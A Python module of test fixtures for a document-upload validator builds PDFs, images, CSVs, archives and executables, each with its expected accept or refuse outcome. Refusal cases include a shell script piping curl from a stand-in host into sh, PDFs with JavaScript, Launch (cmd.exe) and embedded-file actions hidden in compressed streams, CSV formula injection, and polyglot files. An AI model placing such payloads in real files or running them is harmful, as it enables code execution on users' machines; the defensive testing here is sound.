"""Synthetic intake fixtures, built in code (nothing hostile is committed as a file). Each one names the outcome the intake must reach.
Used by the format tests, the sandbox tests and the end-to-end intake matrix (artifacts/milestones/M3a/intake_matrix.json)."""
import gzip, io, pathlib, sys, tarfile, zipfile, zlib
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "src"))

EICAR = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"     # the industry-standard harmless antivirus test string


def mini_pdf(pages=1, catalog_extra=b"", extra_objects=(), tail=b"", page_extra=b"", unlisted=b"", mediabox=b"0 0 595 842"):
    """A minimal, correct PDF built by hand so a test controls every byte (offsets in the xref table are computed)."""
    objs = [b"<< /Type /Catalog /Pages 2 0 R " + catalog_extra + b" >>"]
    kids = b" ".join(b"%d 0 R" % (3 + i) for i in range(pages))
    objs.append(b"<< /Type /Pages /Kids [" + kids + b"] /Count %d >>" % pages)
    for _ in range(pages): objs.append(b"<< /Type /Page /Parent 2 0 R /MediaBox [" + mediabox + b"] " + page_extra + b" >>")
    objs += list(extra_objects)
    out, offs = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"), []
    for i, o in enumerate(objs, 1):
        offs.append(len(out)); out += b"%d 0 obj\n" % i + o + b"\nendobj\n"
    out += unlisted                                         # bytes the cross-reference table does not point at (a reader may still recover them)
    x = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1) + b"".join(b"%010d 00000 n \n" % o for o in offs)
    out += b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objs) + 1, x)
    return bytes(out) + tail


def text_pdf(pages):
    """A correct PDF whose pages carry real text (a standard Helvetica font, one line per string): `pages` is a list of lists of lines.
    Built by hand like mini_pdf, so a test controls every byte; the text layer is what extraction quotes are checked against."""
    n = len(pages)
    objs = [b"<< /Type /Catalog /Pages 2 0 R >>", None, b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"]
    kids = []
    for lines in pages:
        esc = lambda t: t.encode("cp1252").replace(b"\\", b"\\\\").replace(b"(", b"\\(").replace(b")", b"\\)")
        body = b"BT /F1 11 Tf 14 TL 50 790 Td " + b" ".join(b"(" + esc(l) + b") Tj T*" for l in lines) + b" ET"
        objs.append(b"<< /Length %d >>\nstream\n" % len(body) + body + b"\nendstream")
        content_no = len(objs)
        objs.append(b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 3 0 R >> >> /Contents %d 0 R >>" % content_no)
        kids.append(len(objs))
    objs[1] = b"<< /Type /Pages /Kids [" + b" ".join(b"%d 0 R" % k for k in kids) + b"] /Count %d >>" % n
    out, offs = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"), []
    for i, o in enumerate(objs, 1):
        offs.append(len(out)); out += b"%d 0 obj\n" % i + o + b"\nendobj\n"
    x = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1) + b"".join(b"%010d 00000 n \n" % o for o in offs)
    out += b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objs) + 1, x)
    return bytes(out)


def _pil(fmt, size=(64, 48), **kw):
    from PIL import Image
    b = io.BytesIO(); Image.new("RGB", size, (200, 120, 40)).save(b, fmt, **kw); return b.getvalue()


def png(): return _pil("PNG")
def jpeg(): return _pil("JPEG", quality=85)


def png_with_chunk(typ, data):
    """A valid PNG with an extra ancillary chunk inserted before IEND."""
    b = png(); i = b.rindex(b"IEND") - 4
    return b[:i] + len(data).to_bytes(4, "big") + typ + data + zlib.crc32(typ + data).to_bytes(4, "big") + b[i:]


def png_header_only(w, h):
    """A PNG whose header claims w x h pixels (with a valid CRC) and almost no data: the pixel limit must refuse it before any decode."""
    ihdr = w.to_bytes(4, "big") + h.to_bytes(4, "big") + b"\x08\x02\x00\x00\x00"
    chunk = lambda t, d: len(d).to_bytes(4, "big") + t + d + zlib.crc32(t + d).to_bytes(4, "big")
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", zlib.compress(b"\x00" * 16)) + chunk(b"IEND", b"")


def zip_bytes(names=("a.txt",), data=b"hello"):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for n in names: z.writestr(n, data)
    return b.getvalue()


def tar_bytes():
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode="w") as t:
        info = tarfile.TarInfo("a.txt"); info.size = 5; t.addfile(info, io.BytesIO(b"hello"))
    return b.getvalue()


def encrypted_pdf():
    from pypdf import PdfWriter
    w = PdfWriter(); w.add_blank_page(595, 842); w.encrypt(user_password="", owner_password="owner-secret")
    b = io.BytesIO(); w.write(b); return b.getvalue()


def pypdf_with(fn):
    from pypdf import PdfWriter
    w = PdfWriter(); w.add_blank_page(595, 842); fn(w)
    b = io.BytesIO(); w.write(b); return b.getvalue()


def csv_rows(n, cols=3): return ("\n".join(",".join(f"r{i}c{j}" for j in range(cols)) for i in range(n)) + "\n").encode()


def pdf_compressed_object_stream(payload=b"<< /S /JavaScript /JS (app.alert(1)) >>"):
    """PDF 1.5 with a cross-reference STREAM and a Flate-compressed object stream holding object 4 (the OpenAction). The dangerous names never
    appear in the raw bytes, so only a structural walk that resolves compressed objects can find them."""
    head = b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"
    plain = [b"<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>", b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>", b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] >>"]
    out, offs = bytearray(head), {}
    for i, o in enumerate(plain, 1): offs[i] = len(out); out += b"%d 0 obj\n" % i + o + b"\nendobj\n"
    inner = b"4 0 " + payload
    comp = zlib.compress(inner)
    offs[5] = len(out)
    out += b"5 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length %d >>\nstream\n" % len(comp) + comp + b"\nendstream\nendobj\n"
    rows = [b"\x00" + (0).to_bytes(4, "big") + b"\xff\xff"] + [b"\x01" + offs[i].to_bytes(4, "big") + b"\x00\x00" for i in (1, 2, 3)]
    rows += [b"\x02" + (5).to_bytes(4, "big") + b"\x00\x00", b"\x01" + offs[5].to_bytes(4, "big") + b"\x00\x00"]
    xoff = len(out); rows.append(b"\x01" + xoff.to_bytes(4, "big") + b"\x00\x00")
    data = b"".join(rows)
    out += b"6 0 obj\n<< /Type /XRef /Size 7 /W [1 4 2] /Root 1 0 R /Length %d >>\nstream\n" % len(data) + data + b"\nendstream\nendobj\n"
    out += b"startxref\n%d\n%%%%EOF\n" % xoff
    return bytes(out)


JS_STREAM = b"<< /Type /ObjStm /N 1 /First 4 /Length 46 >>\nstream\n5 0 << /S /JavaScript /JS (app.alert(1)) >>\nendstream"

# (name, factory, ok, reason)   reason None when ok
FIXTURES = [
    # ---- accepted
    ("pdf_one_page", lambda: mini_pdf(), True, None),
    ("pdf_twenty_pages", lambda: mini_pdf(pages=20), True, None),
    ("pdf_with_ordinary_link", lambda: mini_pdf(page_extra=b"/Annots [<< /Type /Annot /Subtype /Link /Rect [0 0 1 1] /A << /S /URI /URI (https://example.test/) >> >>]"), True, None),
    ("pdf_open_action_goto_page", lambda: mini_pdf(catalog_extra=b"/OpenAction [3 0 R /Fit]"), True, None),
    ("pdf_from_pypdf", lambda: pypdf_with(lambda w: None), True, None),
    ("png_photo", png, True, None),
    ("jpeg_photo", jpeg, True, None),
    ("csv_bank_statement", lambda: b"date,description,amount\n2025-04-07,Card payment,-12.50\n2025-04-08,Transfer in,250.00\n", True, None),
    ("csv_with_bom_and_crlf", lambda: b"\xef\xbb\xbfdate,amount\r\n2025-05-01,3.20\r\n", True, None),
    ("csv_with_formula_cells", lambda: b"item,amount\n=HYPERLINK(\"http://x.test\"),1\n@SUM(A1),2\n+cmd|' /C calc'!A0,3\n", True, None),
    ("csv_starting_like_a_short_signature", lambda: b"MZ Holdings,BMW lease\n1,2\n", True, None),
    # ---- refused: type
    ("empty", lambda: b"", False, "empty_file"),
    ("plain_text_one_column", lambda: b"Dear practice\nplease find my receipts attached.\n", False, "unsupported_type"),
    ("prose_with_a_comma_is_not_a_table", lambda: b"Dear practice,\nplease find my receipts attached.\n", False, "csv_invalid"),
    ("csv_ragged_rows", lambda: b"a,b,c\n1,2,3\n4,5\n", False, "csv_invalid"),
    ("csv_latin1", lambda: "name,amount\nCafé,1\n".encode("latin-1"), False, "unsupported_type"),
    ("text_with_nul", lambda: b"a,b\n1,\x002\n", False, "unsupported_type"),
    ("gif", lambda: _pil("GIF"), False, "unsupported_type"),
    ("bmp", lambda: _pil("BMP"), False, "unsupported_type"),
    ("tiff", lambda: _pil("TIFF"), False, "unsupported_type"),
    ("webp", lambda: _pil("WEBP"), False, "unsupported_type"),
    ("heic_header", lambda: b"\x00\x00\x00\x18ftypheic\x00\x00\x00\x00mif1heic" + b"\x00" * 64, False, "unsupported_type"),
    ("zip", lambda: zip_bytes(), False, "archive_refused"),
    ("docx_is_a_zip", lambda: zip_bytes(("[Content_Types].xml", "word/document.xml")), False, "archive_refused"),
    ("xlsx_is_a_zip", lambda: zip_bytes(("[Content_Types].xml", "xl/workbook.xml")), False, "archive_refused"),
    ("gzip", lambda: gzip.compress(b"hello"), False, "archive_refused"),
    ("tar", tar_bytes, False, "archive_refused"),
    ("seven_zip_header", lambda: b"7z\xbc\xaf\x27\x1c\x00\x04" + b"\x00" * 24, False, "archive_refused"),
    ("rar_header", lambda: b"Rar!\x1a\x07\x01\x00" + b"\x00" * 24, False, "archive_refused"),
    ("ole_office_macro_container", lambda: b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 504, False, "office_refused"),
    ("rtf", lambda: b"{\\rtf1\\ansi hello}", False, "office_refused"),
    ("elf_executable", lambda: b"\x7fELF\x02\x01\x01" + b"\x00" * 57, False, "executable_refused"),
    ("windows_exe", lambda: b"MZ\x90\x00\x03" + b"\x00" * 59, False, "executable_refused"),
    ("shell_script", lambda: b"#!/bin/sh\ncurl http://x.test | sh\n", False, "executable_refused"),
    ("wasm", lambda: b"\x00asm\x01\x00\x00\x00", False, "executable_refused"),
    # ---- refused: limits
    ("pdf_twenty_one_pages", lambda: mini_pdf(pages=21), False, "too_many_pages"),
    ("over_twenty_megabytes", lambda: b"%PDF-1.7\n" + b"0" * (20 * 1024 * 1024), False, "too_large"),
    ("png_claims_ten_billion_pixels", lambda: png_header_only(100_000, 100_000), False, "too_large"),
    ("png_claims_64_megapixels", lambda: png_header_only(8_000, 8_000), False, "too_large"),            # under Pillow's own bomb limit, over ours
    ("csv_too_many_columns", lambda: csv_rows(2, cols=201), False, "csv_invalid"),
    ("csv_too_many_rows", lambda: csv_rows(100_001, cols=2), False, "csv_invalid"),
    ("csv_over_five_megabytes", lambda: b"a,b\n" + b"1,2\n" * (5 * 1024 * 1024 // 4 + 1), False, "csv_invalid"),
    ("csv_giant_field", lambda: b"a,b\n" + b"x" * 40_000 + b",1\n", False, "csv_invalid"),
    ("csv_broken_quotes", lambda: b'a,b\n"unterminated,1\n', False, "csv_invalid"),
    # ---- refused: damaged
    ("png_truncated", lambda: png()[:60], False, "corrupt_file"),
    ("jpeg_truncated", lambda: jpeg()[:200], False, "corrupt_file"),
    ("pdf_garbage_after_header", lambda: b"%PDF-1.7\n" + b"\x00\xff" * 50, False, "corrupt_file"),
    ("pdf_no_pages", lambda: mini_pdf(pages=0), False, "corrupt_file"),
    # ---- refused: encryption and active content
    ("pdf_encrypted_empty_password", encrypted_pdf, False, "encrypted_pdf"),
    ("pdf_javascript_open_action", lambda: mini_pdf(catalog_extra=b"/OpenAction << /S /JavaScript /JS (app.alert(1)) >>"), False, "active_content"),
    ("pdf_javascript_hex_escaped_name", lambda: mini_pdf(catalog_extra=b"/OpenAction << /S /J#61vaScript /J#53 (app.alert(1)) >>"), False, "active_content"),
    ("pdf_launch_action", lambda: mini_pdf(page_extra=b"/AA << /O << /S /Launch /F (cmd.exe) >> >>"), False, "active_content"),
    ("pdf_submit_form", lambda: mini_pdf(page_extra=b"/Annots [<< /Type /Annot /Subtype /Widget /Rect [0 0 1 1] /A << /S /SubmitForm /F (https://x.test) >> >>]"), False, "active_content"),
    ("pdf_xfa_form", lambda: mini_pdf(catalog_extra=b"/AcroForm << /Fields [] /XFA (x) >>"), False, "active_content"),
    ("pdf_embedded_file", lambda: pypdf_with(lambda w: w.add_attachment("invoice.exe", b"MZ")), False, "active_content"),
    ("pdf_javascript_via_pypdf", lambda: pypdf_with(lambda w: w.add_js("app.alert(1);")), False, "active_content"),
    ("pdf_javascript_in_object_stream", lambda: mini_pdf(extra_objects=(JS_STREAM,)), False, "active_content"),
    ("pdf_javascript_in_compressed_object_stream", pdf_compressed_object_stream, False, "active_content"),
    ("pdf_hex_escaped_javascript_in_an_unlisted_object", lambda: mini_pdf(unlisted=b"9 0 obj\n<< /S /J#61vaScript /J#53 (app.alert(1)) >>\nendobj\n"), False, "active_content"),
    ("pdf_compressed_object_stream_benign", lambda: pdf_compressed_object_stream(b"[3 0 R /Fit]"), True, None),
    ("pdf_launch_action_in_compressed_object_stream", lambda: pdf_compressed_object_stream(b"<< /S /Launch /F (cmd.exe) >>"), False, "active_content"),        # only the action type gives it away
    ("pdf_embedded_file_spec_in_compressed_object_stream", lambda: pdf_compressed_object_stream(b"<< /Type /Filespec /F (pay.exe) /EF << /F 3 0 R >> >>"), False, "active_content"),
    # ---- refused: polyglots
    ("pdf_with_zip_appended", lambda: mini_pdf(tail=zip_bytes()), False, "polyglot"),
    ("pdf_with_bytes_after_eof", lambda: mini_pdf(tail=b"<script>alert(1)</script>"), False, "polyglot"),
    ("png_with_pdf_appended", lambda: png() + mini_pdf(), False, "polyglot"),
    ("png_with_trailing_bytes", lambda: png() + b"hidden payload", False, "polyglot"),
    ("jpeg_with_zip_appended", lambda: jpeg() + zip_bytes(), False, "polyglot"),
    ("jpeg_with_trailing_bytes", lambda: jpeg() + b"hidden payload", False, "polyglot"),
    ("png_with_zip_inside_a_chunk", lambda: png_with_chunk(b"zzZz", zip_bytes()), False, "polyglot"),
    ("jpeg_with_script_in_comment", lambda: jpeg()[:2] + b"\xff\xfe\x00\x1d<script>alert(1)</script>.." + jpeg()[2:], False, "polyglot"),
]
